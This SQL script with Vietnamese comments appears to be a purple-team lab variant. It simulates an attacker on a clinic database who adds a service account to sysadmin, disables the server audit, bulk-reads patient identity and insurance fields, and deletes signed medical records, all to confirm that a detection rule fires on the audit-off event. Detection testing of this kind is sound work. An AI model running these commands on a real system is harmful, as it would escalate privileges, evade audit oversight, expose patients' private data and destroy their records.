-- variant_disable_audit_first.sql  (bien the SC3, chi dung o lan thu danh gia)
-- Kich ban 3 theo thu tu khac: tat audit truoc roi moi doc/xoa benh an.
-- Lab co lap. MITRE: T1562.001 (truoc), T1005/T1485 (sau).
--
-- Y nghia (truong hop tan cong doi thu tu/dien bien khac):
--   Ke tan cong co the tat audit ngay dau de "bit mat" truoc khi pha hoai. Bien the nay chung minh:
--   chinh lenh tat audit da sinh 33205 (action_id AL, class_type A) -> SC3-V4 khop muc critical, khong whitelist tai khoan nao.
--   Sau khi audit OFF,
--   cac buoc DELETE/doc khong con sinh 33205 (dung nhu ke tan cong muon) - nhung da bi phat hien o buoc tat.
--
-- Chi chay o lan thu danh gia, khong dung luc tune. Cach chay: guide §8.6b.
-- Tien de: §7.4 da DROP sysadmin nen phai chay trong phien single-user (net start MSSQLSERVER /mSQLCMD) duoi chinh
--   SVC_HIS_Database (local admin = sysadmin tam thoi); file tu them minh vao sysadmin vinh vien o buoc P2 duoi.
-- Thu tu: P2 len sysadmin -> tat audit -> doc/xoa (doc/xoa khong con 33205). Hai moc VARIANT_P2 va VARIANT_AUDITOFF
--   tach rieng de khang dinh chinh lenh tat audit (khong phai lenh them role) sinh canh bao TP.

-- --- P2 (persistence): len sysadmin de du quyen tat audit + bypass DENY DELETE ---
SELECT SYSUTCDATETIME() AS VARIANT_P2_BatDau;
GO
ALTER SERVER ROLE [sysadmin] ADD MEMBER [CLINIC\SVC_HIS_Database];
GO
SELECT SYSUTCDATETIME() AS VARIANT_P2_KetThuc;
GO

-- Tach 2 khoang (them-role P2 vs tat-audit) cho moc khong the chong lan khi gan nhan.
--   Gan nhan dung --pad 5s (noi moi dau +-5s) -> 2 cua so cham nhau neu gap <= 2*pad = 10s.
--   Them do tre ghi 33205 (QUEUE_DELAY=1000ms). Chon gap 20s (> 2*pad + tre) de canh bao
--   tat-audit (SC3-VAR-AUDITOFF) khong the trum len moc ket thuc them-role (SC3-VAR-P2) -> moc 6b moi vung.
WAITFOR DELAY '00:00:20';
GO

-- --- B1: tat audit truoc (anti-forensics som). Chinh lenh nay sinh 33205 voi action_id = AL -> SC3-V4 bat ---
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_BatDau;
GO
USE master;
GO
ALTER SERVER AUDIT [Audit_BaoVeDuLieuBenhAn_TT13] WITH (STATE = OFF);
GO
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_KetThuc;
GO

-- B2: doc hang loat + xoa benh an da ky. Luc nay audit da OFF nen khong sinh 33205 (dung y do tan cong).
--     Lenh tat audit o B1 thi da duoc ghi.
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE DaKySoTT13 = 1;
GO
